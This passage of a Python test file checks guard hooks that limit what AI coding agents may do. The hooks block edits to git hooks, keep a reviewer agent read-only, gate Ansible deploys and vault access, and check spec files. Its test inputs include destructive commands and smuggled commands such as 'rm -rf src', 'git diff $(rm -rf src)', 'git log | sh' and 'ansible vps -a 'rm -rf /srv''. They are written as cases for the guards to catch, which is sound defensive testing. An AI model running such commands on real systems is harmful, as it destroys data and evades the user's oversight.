        self.assert_asks(self.call("Bash", command="echo '[]' > .agents/after-edit.json"), "after-edit.json")

    def test_reading_the_validation_file_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="cat .agents/validation.json"))

    def test_reading_the_validation_file_discarding_errors_is_allowed(self):
        command = "cat .agents/validation.json 2>/dev/null; ls .agents 2>&1"

        self.assert_allowed(self.call("Bash", command=command))

    def test_writing_the_validation_file_after_discarding_errors_asks_the_user(self):
        command = "echo x 2>/dev/null > .agents/validation.json"

        self.assert_asks(self.call("Bash", command=command), "validation.json")

    def test_devin_shell_command_skipping_the_hooks_is_blocked(self):
        self.assert_blocked(self.call("exec", command="git commit --no-verify -m x", shell_id="main"), "--no-verify")

    def test_devin_plain_shell_command_is_allowed(self):
        self.assert_allowed(self.call("exec", command="git status", shell_id="main"))

    def test_devin_edit_of_a_hook_is_blocked_whatever_the_path_field_is_called(self):
        hook = str(self.project / ".githooks/validate")
        for field in ("file_path", "path", "target_file"):
            self.assert_blocked(self.call("edit", **{field: hook}), ".githooks")

    def test_devin_write_dropping_a_validation_command_is_blocked_since_it_cannot_ask(self):
        result = self.call("write", file_path=str(self.validation), content='{"commit": ["build"]}')

        self.assert_blocked(result, "ask the user")

    def test_devin_write_adding_a_validation_command_is_allowed(self):
        content = json.dumps({"commit": ["build", "test", "lint"], "push": ["slow test"]})

        self.assert_allowed(self.call("write", file_path=str(self.validation), content=content))

    def test_devin_edit_of_the_validation_file_that_cannot_be_read_is_blocked(self):
        self.assert_blocked(self.call("edit", file_path=str(self.validation), unknown_field="x"), "ask the user")

    def test_devin_edit_of_the_settings_that_cannot_be_read_is_blocked(self):
        self.assert_blocked(self.call("edit", file_path=str(self.settings), unknown_field="x"), "cannot be checked")

    def test_editing_a_devin_hook_script_is_blocked(self):
        path = str(self.project / ".devin/hooks/guard.py")

        self.assert_blocked(self.call("edit", file_path=path), ".devin/hooks")

    def test_taking_the_guard_out_of_the_devin_hooks_is_blocked(self):
        registered = {"PreToolUse": [{"matcher": "exec", "hooks": [{"type": "command", "command": "sh .devin/hooks/guard"}]}]}
        path = self.write(".devin/hooks.v1.json", json.dumps(registered))

        self.assert_blocked(self.call("write", file_path=str(path), content="{}"), "guard")
        self.assert_blocked(self.call("exec", command="rm .devin/hooks.v1.json"), "settings")

    def patch(self, *lines, field="patch"):
        return self.call("apply_patch", **{field: "\n".join(["*** Begin Patch", *lines, "*** End Patch"])})

    def test_patch_of_a_hook_is_blocked_whatever_the_field_is_called(self):
        for field in ("patch", "input", "command"):
            result = self.patch("*** Update File: .githooks/validate", "@@", "-x", "+exit 0", field=field)
            self.assert_blocked(result, ".githooks")

    def test_patch_deleting_or_moving_a_guarded_file_is_blocked(self):
        self.assert_blocked(self.patch("*** Delete File: .githooks/validate"), ".githooks")
        self.assert_blocked(self.patch("*** Update File: x", "*** Move to: .githooks/validate"), ".githooks")
        self.assert_blocked(self.patch("*** Delete File: .agents/validation.json"), "ask the user")

    def test_patch_of_the_validation_file_is_judged_by_what_it_leaves(self):
        dropped = self.patch("*** Update File: .agents/validation.json", "@@", '     "build",', '-    "test"', '+    "x"')
        added = self.patch("*** Update File: .agents/validation.json", "@@", '     "build",', '+    "lint",', '     "test"')

        self.assert_blocked(dropped, "ask the user")
        self.assert_allowed(added)

    def test_patch_of_other_files_is_allowed(self):
        self.assert_allowed(self.patch("*** Add File: a.py", "+x", "*** Update File: b.py", "@@", "-x", "+# .githooks/validate"))

    def test_patch_run_in_the_shell_is_checked(self):
        command = "apply_patch <<'EOF'\n*** Begin Patch\n*** Delete File: .githooks/validate\n*** End Patch\nEOF"

        self.assert_blocked(self.call("Bash", command=command), ".githooks")

    def test_devin_tool_the_guard_does_not_know_is_allowed(self):
        self.assert_allowed(self.call("write_to_process", input="y"))

    def test_first_validation_file_is_allowed(self):
        self.validation.unlink()

        result = self.call("Write", file_path=str(self.validation), content='{"commit": ["build"]}')

        self.assert_allowed(result)


SPEC = """# Place order

- Date: 2026-01-10
- Status: Approved
- Prototype: Not applicable

## Scenarios

### S1. Valid widget order is placed

Given widget W1234 costs 10.00 in the catalog
When a customer orders 3 of W1234
Then the order is placed with amount to bill 30.00

### S2. Invoice prints on one page

Given an order with 12 lines
When staff prints its invoice
Then all 12 lines fit on one A4 page
Verified by: manual. Print to PDF and count pages. Reason: depends on the printer driver.

## Checks

- C1: The app builds with no warnings. Verified by: command `build`.

## Non-functional requirements

- N1: Placing an order responds within 1 s. Verified by: load test.
"""

PLAN = """# Plan: Place order

- Spec: [SPEC.md](SPEC.md)
- Branch: feat/place-order
- Status: Approved

## Tasks

| ID | Title | Depends on | Status |
|----|-------|------------|--------|
| T1 | Place the order | - | done |
| T2 | Print the invoice | T1 | todo |

## T1. Place the order

- Goal: orders can be placed.
- Files: src/orders.py
- Scenarios: S1
- Requirements: N1
- Checks: C1
- Model: high

## T2. Print the invoice

- Goal: invoices print.
- Files: src/invoice.py
- Scenarios: S2
- Model: small
"""


class CheckSpecsTest(ProjectCase):
    def check(self, spec=SPEC, plan=PLAN, *args):
        folder = self.project / "docs/specs/2026-01-10-place-order"
        folder.mkdir(parents=True, exist_ok=True)
        (folder / "SPEC.md").write_text(spec)
        if plan:
            (folder / "PLAN.md").write_text(plan)

        return subprocess.run(
            [sys.executable, str(CHECK_SPECS), *args],
            cwd=self.project, capture_output=True, text=True,
        )

    def assert_refused(self, result, reason):
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn(reason, result.stderr)

    def test_complete_spec_and_plan_pass(self):
        result = self.check()

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_run_record_tables_are_not_tasks(self):
        run = "\n## Run 2026-01-11\n\n| Task | Commit | Model |\n|------|--------|-------|\n| T1 | abc1234 | high |\n"

        result = self.check(plan=PLAN + run)

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_project_without_specs_passes(self):
        result = subprocess.run([sys.executable, str(CHECK_SPECS)], cwd=self.project, capture_output=True, text=True)

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_unknown_status_is_refused(self):
        self.assert_refused(self.check(SPEC.replace("Status: Approved", "Status: Ready")), "Status must be")

    def test_approved_spec_with_an_unknown_is_refused(self):
        self.assert_refused(self.check(SPEC.replace("costs 10.00", "costs ???")), "???")

    def test_draft_spec_may_hold_unknowns(self):
        spec = SPEC.replace("Status: Approved", "Status: Draft").replace("costs 10.00", "costs ???")

        self.assertEqual(self.check(spec, None).returncode, 0)

    def test_scenario_id_used_twice_is_refused(self):
        self.assert_refused(self.check(SPEC.replace("### S2.", "### S1.")), "S1 is used twice")

    def test_check_without_a_verification_method_is_refused(self):
        self.assert_refused(self.check(SPEC.replace(" Verified by: command `build`.", "")), "C1 has no `Verified by`")

    def test_scenario_with_an_unknown_method_is_refused(self):
        self.assert_refused(self.check(SPEC.replace("Verified by: manual.", "Verified by: looking.")), "S2")

    def test_manual_scenario_without_steps_is_refused(self):
        spec = SPEC.replace(" Print to PDF and count pages. Reason: depends on the printer driver.", "")

        self.assert_refused(self.check(spec), "S2")

    def test_approved_plan_of_a_draft_spec_is_refused(self):
        self.assert_refused(self.check(SPEC.replace("Status: Approved", "Status: Draft")), "spec is not Approved")

    def test_approved_plan_without_a_prototype_decision_is_refused(self):
        self.assert_refused(self.check(SPEC.replace("Prototype: Not applicable", "Prototype:")), "Prototype")

    def test_scenario_no_task_covers_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("- Scenarios: S2\n", "")), "S2 is covered by no task")

    def test_scenario_two_tasks_cover_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("- Scenarios: S2", "- Scenarios: S1, S2")), "S1 is covered by 2 tasks")

    def test_requirement_no_task_covers_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("- Requirements: N1\n", "")), "N1 is covered by no task")

    def test_task_naming_a_scenario_the_spec_lacks_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("- Scenarios: S2", "- Scenarios: S2, S9")), "S9")

    def test_task_in_the_table_without_a_section_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("## T2. Print the invoice", "## Print the invoice")), "T2")

    def test_unknown_task_status_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("| T1 | todo |", "| T1 | waiting |")), "waiting")

    def test_dependency_on_a_missing_task_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("| T1 | todo |", "| T7 | todo |")), "T7")

    def test_task_started_before_its_dependency_is_done_is_refused(self):
        plan = PLAN.replace("| - | done |", "| - | todo |").replace("| T1 | todo |", "| T1 | in-progress |")

        self.assert_refused(self.check(plan=plan), "T2 is in-progress but T1 is todo")

    def test_tasks_depending_on_each_other_are_refused(self):
        plan = PLAN.replace("| Place the order | - | done |", "| Place the order | T2 | todo |")

        self.assert_refused(self.check(plan=plan), "depend on each other")

    def test_task_without_files_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("- Files: src/invoice.py\n", "")), "T2 has no Files")

    def test_finished_task_may_name_a_model_of_its_time(self):
        result = self.check(plan=PLAN.replace("- Model: high", "- Model: default"))

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_plan_with_tasks_left_names_one_branch(self):
        plan = PLAN.replace("feat/place-order", "feat/a; round 2: feat/b")

        self.assert_refused(self.check(plan=plan), "Branch must name the one branch")
        finished = self.check(plan=plan.replace("| todo |", "| done |"))
        self.assertEqual(finished.returncode, 0, finished.stderr)

    def test_task_with_an_unknown_model_is_refused(self):
        self.assert_refused(self.check(plan=PLAN.replace("- Model: small", "- Model: tiny")), "Model")

    def test_only_the_given_spec_folders_are_checked(self):
        other = self.project / "docs/specs/2025-01-01-old"
        other.mkdir(parents=True)
        (other / "SPEC.md").write_text("# Old\n\n- Status: Whatever\n")

        result = self.check(SPEC, PLAN, "docs/specs/2026-01-10-place-order/PLAN.md")

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assert_refused(self.check(), "2025-01-01-old")


class AgentRulesTest(unittest.TestCase):
    BLOCKED = 2

    def run_as(self, agent, command):
        call = {"tool_name": "Bash", "tool_input": {"command": command}}
        if agent:
            call["agent_type"] = agent

        return subprocess.run([sys.executable, str(AGENT_RULES)], input=json.dumps(call), capture_output=True, text=True)

    def assert_blocked(self, agent, command, reason):
        result = self.run_as(agent, command)
        self.assertEqual(result.returncode, self.BLOCKED, f"{command}: {result.stderr}")
        self.assertIn(reason, result.stderr)

    def assert_allowed(self, agent, command):
        result = self.run_as(agent, command)
        self.assertEqual(result.returncode, 0, f"{command}: {result.stderr}")

    def test_main_session_is_not_restricted(self):
        self.assert_allowed(None, "git push origin main")

    def test_unknown_agent_is_not_restricted(self):
        self.assert_allowed("Explore", "rm -rf build")

    def test_reviewer_may_read_history(self):
        for command in (
            "git diff abc123..HEAD",
            "git --no-pager log --oneline -20 | head -5",
            "git -C .worktrees/T1 show HEAD:src/app.py",
            "git diff $(git merge-base HEAD main)..HEAD -- src 2>/dev/null",
            "git branch --show-current && git status --short",
            "git log --format='%an <%ae>' -1",
        ):
            self.assert_allowed("rs-code-reviewer", command)

    def test_reviewer_may_filter_what_it_reads(self):
        for command in (
            'git grep -nE "TODO|FIXME" -- src',
            "git show HEAD:src/app.py | sed -n '10,40p;/end/q'",
            "sed -n 1,80p src/app.py",
            "git diff --name-only | while read f; do wc -l \"$f\"; done",
            "git log --oneline | awk '{print $1}' | sort -u",
            "cd src && pwd && find . -name '*.py' | xargs grep -n main",
            "git remote -v; git config user.name; git branch --contains HEAD; git tag -l 'v*'",
        ):
            self.assert_allowed("rs-code-reviewer", command)

    def test_reviewer_may_not_change_files_with_a_filter(self):
        for command in (
            "sed -i 1d src/app.py",
            "sed -n 'w src/app.py' x",
            "sed 's/a/b/e' x",
            "sort -o src/app.py x",
            "awk '{print > \"src/app.py\"}' x",
            "find . -name '*.py' -delete",
            "find . -exec rm {} +",
            "git log | xargs rm",
            "git branch -v -D feat",
            "git config user.name x",
            "git remote add x y",
        ):
            self.assert_blocked("rs-code-reviewer", command, "only reads")

    def test_refusal_names_the_refused_command(self):
        self.assert_blocked("rs-code-reviewer", "git log -1 && rm -rf src", "Refused: rm -rf src")

    def test_reviewer_may_not_change_the_repository(self):
        for command in ("git commit -am x", "git checkout main", "git reset --hard HEAD~1", "git branch -D feat", "git stash"):
            self.assert_blocked("rs-code-reviewer", command, "read-only git")

    def test_reviewer_may_not_run_other_programs(self):
        for command in ("rm -rf src", "python fix.py", "git log | sh", "npm test"):
            self.assert_blocked("rs-code-reviewer", command, "read-only git")

    def test_reviewer_may_not_write_files_from_git_output(self):
        self.assert_blocked("rs-code-reviewer", "git diff > src/app.py", "read-only git")
        self.assert_blocked("rs-code-reviewer", "git diff --output=src/app.py", "read-only git")

    def test_reviewer_may_not_hide_a_command_inside_another(self):
        self.assert_blocked("rs-code-reviewer", "git diff $(rm -rf src)", "read-only git")

    def test_reviewer_from_a_plugin_is_held_to_the_same_rules(self):
        self.assert_blocked("development:rs-code-reviewer", "git commit -am x", "read-only git")

    def test_verifier_may_run_the_app_and_read_history(self):
        for command in ("npm run dev &", "dotnet test --filter S1", "git log -1", "npx playwright screenshot http://localhost:5000 evidence/verify-S1.png"):
            self.assert_allowed("rs-verifier", command)

    def test_verifier_may_not_change_the_repository(self):
        for command in ("git commit -am x", "git add -A && git push", "git checkout -- src"):
            self.assert_blocked("rs-verifier", command, "git")

    def test_gate_runner_may_run_the_gate_but_not_change_the_repository(self):
        self.assert_allowed("rs-gate-runner", ".githooks/validate all")
        self.assert_blocked("rs-gate-runner", "git stash && dotnet test", "git")

    def test_implementer_may_commit_but_not_push(self):
        self.assert_allowed("rs-task-implementer", "git add -A && git commit -m x")
        for command in (
            "git commit -m x && git push origin feat",
            "git commit -F - <<'EOF' && git push\nx\nEOF",
            "if true; then git push; fi",
            "timeout 60 git -C .worktrees/T1 push",
            "bash -c 'git push'",
        ):
            self.assert_blocked("rs-task-implementer", command, "push")

    def test_push_named_in_a_commit_message_is_allowed(self):
        self.assert_allowed("rs-task-implementer", "git commit -F - <<'EOF'\nExplain git push\nEOF")


class PullRequestGuardTest(unittest.TestCase):
    BLOCKED = 2
    FOOTER = "\N{ROBOT FACE} Generat" + "ed with an agent"

    def call(self, tool, tool_input):
        call = {"tool_name": tool, "tool_input": tool_input}
        return subprocess.run([sys.executable, str(PR_GUARD)], input=json.dumps(call), capture_output=True, text=True)

    def assert_blocked(self, result):
        self.assertEqual(result.returncode, self.BLOCKED, result.stderr)
        self.assertIn("no AI attribution", result.stderr)

    def assert_allowed(self, result):
        self.assertEqual(result.returncode, 0, result.stderr)

    def shell(self, command, tool="Bash"):
        return self.call(tool, {"command": command})

    def test_attribution_in_body_is_blocked(self):
        self.assert_blocked(self.shell(f'gh pr create --title "Fix" --body "Done.\n\n{self.FOOTER}"'))

    def test_attribution_in_heredoc_body_is_blocked(self):
        self.assert_blocked(self.shell(f'gh pr create --title Fix --body "$(cat <<EOF\nDone.\n\n{self.FOOTER}\nEOF\n)"'))

    def test_co_author_trailer_is_blocked(self):
        self.assert_blocked(self.shell('gh pr edit 12 --body "Co-Authored-By: Agent <a@b.c>"'))

    def test_options_before_the_subcommand_are_read(self):
        self.assert_blocked(self.shell(f'gh -R o/r pr create --body "{self.FOOTER}"'))

    def test_attribution_in_body_file_is_blocked(self):
        with tempfile.TemporaryDirectory() as folder:
            body = (Path(folder) / "body.md").as_posix()
            Path(body).write_text(f"Done.\n\n{self.FOOTER}\n", encoding="utf-8")
            self.assert_blocked(self.shell(f"gh pr create --title Fix --body-file {body}"))
            self.assert_blocked(self.shell(f"glab mr create -F {body}"))

    def test_devin_shell_tool_is_checked(self):
        self.assert_blocked(self.shell(f'gh pr create --body "{self.FOOTER}"', tool="exec"))

    def test_pull_request_tool_is_checked(self):
        self.assert_blocked(self.call("mcp__github__create_pull_request", {"title": "Fix", "body": self.FOOTER}))

    def test_clean_pull_request_is_allowed(self):
        self.assert_allowed(self.shell('gh pr create --title "Fix login" --body "Refresh failed on clock skew."'))
        self.assert_allowed(self.call("mcp__github__create_pull_request", {"title": "Fix", "body": "Done."}))

    def test_other_commands_are_allowed(self):
        self.assert_allowed(self.shell(f'echo "{self.FOOTER}"'))
        self.assert_allowed(self.shell(f'gh pr view 12 && echo "{self.FOOTER}"'))
        self.assert_allowed(self.call("mcp__github__list_issues", {"body": self.FOOTER}))


class AnsibleGuardTest(unittest.TestCase):
    BLOCKED = 2

    def call(self, command, tool="Bash"):
        call = {"tool_name": tool, "tool_input": {"command": command}}
        return subprocess.run([sys.executable, str(ANSIBLE_GUARD)], input=json.dumps(call), capture_output=True, text=True)

    def assert_asks(self, command):
        result = self.call(command)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(result.stdout)["hookSpecificOutput"]["permissionDecision"], "ask", command)

    def assert_allowed(self, command):
        result = self.call(command)
        self.assertEqual((result.returncode, result.stdout), (0, ""), f"{command}: {result.stderr}")

    def test_applying_a_playbook_asks_the_user(self):
        for command in (
            "ansible-playbook site.yml",
            "cd infra && uv run ansible-playbook -i inventory.yml site.yml --diff",
            "VPS_HOST=x /usr/bin/ansible-playbook site.yml",
            "echo $(ansible-playbook site.yml)",
            "if true; then ansible-playbook site.yml; fi",
            "for host in a b; do ansible-playbook site.yml -l $host; done",
            "sudo -u deploy ansible-playbook site.yml",
            "timeout 600 ansible-playbook site.yml",
            "env -u X ansible-playbook site.yml",
            "uvx --from ansible-core ansible-playbook site.yml",
            "echo site.yml | xargs ansible-playbook",
            "cat <<'EOF' > /tmp/hosts && ansible-playbook -i /tmp/hosts site.yml\nvps\nEOF",
            "python3 -m ansible playbook site.yml",
            "ansible-playbook -iCluster -uCI site.yml",
            "ansible-pull -U https://example.com/x.git",
            "ansible-navigator run site.yml",
        ):
            self.assert_asks(command)

    def test_dry_run_and_inspection_are_allowed(self):
        for command in (
            "ansible-playbook site.yml --check --diff",
            "ansible-playbook -CD site.yml --limit vps",
            "ansible-playbook site.yml --syntax-check",
            "ansible-playbook site.yml --list-tasks",
            "ansible-lint && yamllint .",
            "ansible-galaxy collection install -r requirements.yml",
        ):
            self.assert_allowed(command)

    def test_ad_hoc_command_that_may_change_a_host_asks_the_user(self):
        for command in ("ansible vps -a 'rm -rf /srv'", "ansible vps -b -m ansible.builtin.apt -a name=htop"):
            self.assert_asks(command)

    def test_read_only_ad_hoc_command_is_allowed(self):
        for command in ("ansible vps -m ping", "ansible all -m ansible.builtin.setup", "ansible vps -C -m apt -a name=htop"):
            self.assert_allowed(command)

    def test_opening_the_vault_is_blocked(self):
        for command in ("ansible-vault view group_vars/all/vault.yml", "ansible-vault -v decrypt secrets.yml"):
            result = self.call(command)
            self.assertEqual(result.returncode, self.BLOCKED, command)
            self.assertIn("secrets stay encrypted", result.stderr)

    def test_encrypting_a_value_is_allowed(self):
        self.assert_allowed("ansible-vault encrypt group_vars/all/vault.yml")

    def test_playbook_named_in_a_commit_message_is_allowed(self):
        self.assert_allowed("git commit -F - <<'EOF'\nRun ansible-playbook site.yml from CI\nEOF")

    def test_agent_that_cannot_ask_is_refused(self):
        result = self.call("ansible-playbook site.yml", tool="exec")

        self.assertEqual(result.returncode, self.BLOCKED)
        self.assertIn("ask the user", result.stderr)

    def test_other_tools_are_not_checked(self):
        self.assertEqual(self.call("ansible-playbook site.yml", tool="Write").returncode, 0)


class AnsibleGuardScriptTest(unittest.TestCase):
    """Scripts that wrap ansible-playbook, such as a project's deploy script."""

    BLOCKED = 2

    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name)
        (self.root / "deploy").mkdir()
        self.write("deploy/deploy.sh", '#!/bin/sh\ncd "$(dirname "$0")"\nexec ansible-playbook deploy.yml "$@"\n')
        self.write("deploy/lint.sh", "#!/bin/sh\nansible-playbook --syntax-check deploy.yml\n")
        self.write("deploy/notes.sh", "#!/bin/sh\necho 'run ansible-playbook by hand'\n")

    def write(self, name, text):
        (self.root / name).write_text(text)

    def call(self, command, *options, tool="Bash"):
        call = {"tool_name": tool, "cwd": str(self.root), "tool_input": {"command": command}}
        return subprocess.run([sys.executable, str(ANSIBLE_GUARD), *options], input=json.dumps(call), capture_output=True, text=True)

    def assert_asks(self, command):
        result = self.call(command)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotEqual(result.stdout, "", f"{command} ran without an ask")
        self.assertEqual(json.loads(result.stdout)["hookSpecificOutput"]["permissionDecision"], "ask", command)

    def assert_allowed(self, command):
        result = self.call(command)
        self.assertEqual((result.returncode, result.stdout), (0, ""), f"{command}: {result.stderr}")

    def test_script_that_applies_a_playbook_asks_the_user(self):
        for command in (
            "deploy/deploy.sh",
            "./deploy/deploy.sh -e x=y",
            "cd deploy && ./deploy.sh",
            f"{self.root.as_posix()}/deploy/deploy.sh",
            "env deploy/deploy.sh",
            "sh deploy/deploy.sh",
            "bash ./deploy/deploy.sh remove-dump",
            "bash deploy/deploy.sh -c x",
        ):
            self.assert_asks(command)

    def test_script_run_through_a_shell_string_or_subshell_asks_the_user(self):
        for command in (
            "bash -c 'deploy/deploy.sh'",
            "sh -c 'cd deploy && ./deploy.sh'",
            "(cd deploy && ./deploy.sh)",
            "pushd deploy && ./deploy.sh",
            "bash -c 'ansible-playbook site.yml'",
        ):
            self.assert_asks(command)

    def test_script_after_an_escaped_quote_asks_the_user(self):
        for command in (
            "echo it\\'s && deploy/deploy.sh",
            'echo "\\"" && deploy/deploy.sh',
        ):
            self.assert_asks(command)

    def test_script_run_through_shell_options_eval_source_or_braces_asks_the_user(self):
        for command in (
            "bash -lc 'deploy/deploy.sh'",
            "bash -e -c 'deploy/deploy.sh'",
            "bash -o pipefail -c 'deploy/deploy.sh'",
            "eval deploy/deploy.sh",
            "eval 'cd deploy && ./deploy.sh'",
            "source deploy/deploy.sh",
            ". deploy/deploy.sh",
            "{ cd deploy && ./deploy.sh; }",
        ):
            self.assert_asks(command)

    def test_quoted_operator_in_a_harmless_command_is_allowed(self):
        self.assert_allowed("echo 'a && deploy/deploy.sh'")

    def test_script_is_found_from_the_folder_the_line_moved_to(self):
        self.assert_asks("cd deploy; timeout 60 ./deploy.sh")

    def test_script_that_only_checks_a_playbook_is_allowed(self):
        self.assert_allowed("deploy/lint.sh")

    def test_script_that_only_names_a_playbook_run_is_allowed(self):
        self.assert_allowed("deploy/notes.sh")

    def test_agent_that_cannot_run_a_script_that_applies_is_refused(self):
        for result in (self.call("deploy/deploy.sh", tool="exec"), self.call("deploy/deploy.sh", "--no-ask")):
            self.assertEqual(result.returncode, self.BLOCKED)
            self.assertIn("ask the user", result.stderr)


SLN = (
    "\ufeff\r\nMicrosoft Visual Studio Solution File, Format Version 12.00\r\n"
    'Project("{2150E333-8FDC-42A3-9474-1A3956D46DE8}") = "Solution Items", "Solution Items", "{22222222-2222-2222-2222-222222222222}"\r\n'
    "\tProjectSection(SolutionItems) = preProject\r\n"
    "\t\tgone.md = gone.md\r\n"
    "\tEndProjectSection\r\n"
    "EndProject\r\n"
    "Global\r\nEndGlobal\r\n"
)


class SolutionItemsTest(ProjectCase):
    def setUp(self):
        super().setUp()
        git(self.project, "init")
        for name in ("README.md", "docs/specs/a.md", ".github/workflows/ci.yml", "src/App/App.csproj", "src/App/notes.md"):
            path = self.project / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text("")

    def run_check(self, *args):
        return subprocess.run(
            [sys.executable, str(SOLUTION_ITEMS), *args],
            cwd=self.project, capture_output=True, text=True,
        )

    def test_files_outside_projects_missing_from_the_solution_fail(self):
        (self.project / "App.slnx").write_text("<Solution />\n")

        result = self.run_check()

        self.assertEqual(result.returncode, 1)
        self.assertIn("Missing docs/specs/a.md", result.stdout)
        self.assertIn("Missing .github/workflows/ci.yml", result.stdout)
        self.assertNotIn("notes.md", result.stdout)

    def test_fix_maps_files_to_folders_that_mirror_their_directories(self):
        (self.project / "App.slnx").write_text("<Solution />\n")

        self.run_check("--fix")

        text = (self.project / "App.slnx").read_text()
        self.assertIn('<Folder Name="/docs/specs/">\n    <File Path="docs/specs/a.md" />', text)
        self.assertIn('<Folder Name="/Solution Items/">\n    <File Path="README.md" />', text)
        self.assertEqual(self.run_check().returncode, 0)

    def test_fix_removes_deleted_files_and_their_emptied_folder(self):
        (self.project / "App.slnx").write_text(
            '<Solution>\n  <Folder Name="/old/">\n    <File Path="old/x.md" />\n  </Folder>\n</Solution>\n'
        )

        self.run_check("--fix")

        self.assertNotIn("/old/", (self.project / "App.slnx").read_text())

    def test_fix_nests_sln_folders_and_keeps_bom_and_line_endings(self):
        (self.project / "App.sln").write_bytes(SLN.encode("utf-8"))

        self.run_check("--fix")

        raw = (self.project / "App.sln").read_bytes()
        text = raw.decode("utf-8-sig")
        self.assertTrue(raw.startswith(b"\xef\xbb\xbf"))
        self.assertNotIn("\n", text.replace("\r\n", ""))
        self.assertNotIn("gone.md", text)
        self.assertIn("\t\tdocs\\specs\\a.md = docs\\specs\\a.md", text)
        self.assertIn("GlobalSection(NestedProjects)", text)
        self.assertEqual(self.run_check().returncode, 0)

    def test_config_extends_and_narrows_the_defaults(self):
        (self.project / "App.slnx").write_text("<Solution />\n")
        (self.project / "deploy").mkdir()
        (self.project / "deploy/run.sh").write_text("")
        (self.project / ".agents").mkdir()
        (self.project / ".agents/solution-items.json").write_text('{"include": ["deploy/**"], "exclude": ["docs/**"]}')

        result = self.run_check()

        self.assertIn("Missing deploy/run.sh", result.stdout)
        self.assertNotIn("docs/", result.stdout)


class AfterEditTest(ProjectCase):
    def setUp(self):
        super().setUp()
        git(self.project, "init")
        git(self.project, "config", "user.name", "t")
        git(self.project, "config", "user.email", "t@t")
        (self.project / ".agents").mkdir()
        (self.project / "src").mkdir()
        self.file = self.project / "src/a.cs"
        self.file.write_text("x")

    def configure(self, *commands):
        (self.project / ".agents/after-edit.json").write_text(json.dumps(list(commands)))

    def edit(self, path=None, tool="Edit", tool_input=None, env=None, **caller):
        tool_input = tool_input or {"file_path": str(path or self.file)}
        return self.hook([], {"tool_name": tool, "tool_input": tool_input, **caller}, env)

    def hook(self, arguments, call, env=None):
        result = subprocess.run(
            [sys.executable, str(AFTER_EDIT), *arguments], input=json.dumps({"cwd": str(self.project), **call}),
            capture_output=True, text=True,
            env={**os.environ, "CLAUDE_PROJECT_DIR": "", "DEVIN_PROJECT_DIR": "", **(env or {})},
        )
        self.assertEqual((result.returncode, result.stderr), (0, ""))
        return result.stdout

    def shell(self, text, **caller):
        """A shell command of an agent: the hook before it, then the command."""
        self.assertEqual(self.hook(["record"], {"tool_name": "Bash", "tool_input": {"command": text}, **caller}), "")
        subprocess.run(text, shell=True, cwd=self.project, check=True, capture_output=True)

    def test_matching_command_gets_the_edited_file_relative_to_the_root(self):
        self.configure("{python} -c \"import sys; open(sys.argv[1], 'a').write('!')\" {changed:*.cs}")

        self.assertEqual(self.edit(), "")
        self.assertEqual(self.file.read_text(), "x!")

    def test_command_whose_pattern_does_not_match_is_skipped(self):
        self.configure("{python} -c \"raise SystemExit(1)\" {changed:*.ts}")

        self.assertEqual(self.edit(), "")

    def test_failing_command_is_reported_to_the_agent_without_blocking(self):
        self.configure("{python} -c \"import sys; print('bad format'); sys.exit(3)\" {changed}")

        context = json.loads(self.edit())["hookSpecificOutput"]["additionalContext"]

        self.assertIn("bad format", context)

    def test_file_outside_the_project_is_skipped(self):
        self.configure("{python} -c \"raise SystemExit(1)\" {changed}")
        outside = tempfile.TemporaryDirectory()
        self.addCleanup(outside.cleanup)
        path = Path(outside.name) / "b.cs"
        path.write_text("x")

        self.assertEqual(self.edit(path), "")

    def test_without_config_nothing_runs(self):
        self.assertEqual(self.edit(), "")

    def test_invalid_config_is_reported(self):
        (self.project / ".agents/after-edit.json").write_text('{"finsh": []}')

        self.assertIn("unknown keys finsh", self.edit())

    def finish(self, env=None, **caller):
        event = "SubagentStop" if "agent_id" in caller else "Stop"
        return self.hook(["finish"], {"hook_event_name": event, **caller}, env)

    LOG = "{python} -c \"import sys; open('log.txt', 'a').write(' '.join(sys.argv[1:]) + chr(10))\" "

    FORMAT = (
        "{python} -c \"import pathlib, sys; "
        "[p.write_text(p.read_text().upper()) for p in map(pathlib.Path, sys.argv[1:])]\" {changed:*.cs}"
    )
    # Fails until the tool is there, which changes nothing git sees.
    RESTORED = "{python} -c \"import os, sys; print('tool missing'); sys.exit(not os.path.exists('tool.txt'))\" {changed}"

    def log(self, root=None):
        path = (root or self.project) / "log.txt"
        return path.read_text().splitlines() if path.is_file() else []

    def on_finish(self, *commands):
        """Commands for `finish`, in a repository with everything committed long before the agent came."""
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": commands}))
        with mock.patch.dict(os.environ, {"GIT_COMMITTER_DATE": "2026-01-01T00:00:00"}):
            self.worktree()

    def test_object_config_runs_edit_commands_after_edits_only(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({
            "edit": [self.LOG + "edit {changed}"], "finish": [self.LOG + "finish {changed}"],
        }))

        self.edit()

        self.assertEqual(self.log(), ["edit src/a.cs"])

    def test_finish_runs_commands_in_order_on_every_changed_file(self):
        (self.project / "src/b.cs").write_text("y")
        (self.project / ".agents/after-edit.json").write_text(json.dumps({
            "finish": [self.LOG + "first {changed:*.cs}", self.LOG + "--include={changed:*.cs:;}"],
        }))

        self.assertEqual(self.finish(), "")

        self.assertEqual(self.log(), ["first src/a.cs src/b.cs", "--include=src/a.cs;src/b.cs"])

    def test_finish_does_not_run_again_on_the_same_tree(self):
        (self.project / ".agents/after-edit.json").write_text(json.dumps({"finish": [self.LOG + "{changed:*.cs}"]}))
        (self.project / ".git/info/exclude").write_text("log.txt\n")

        self.finish()
        self.finish()
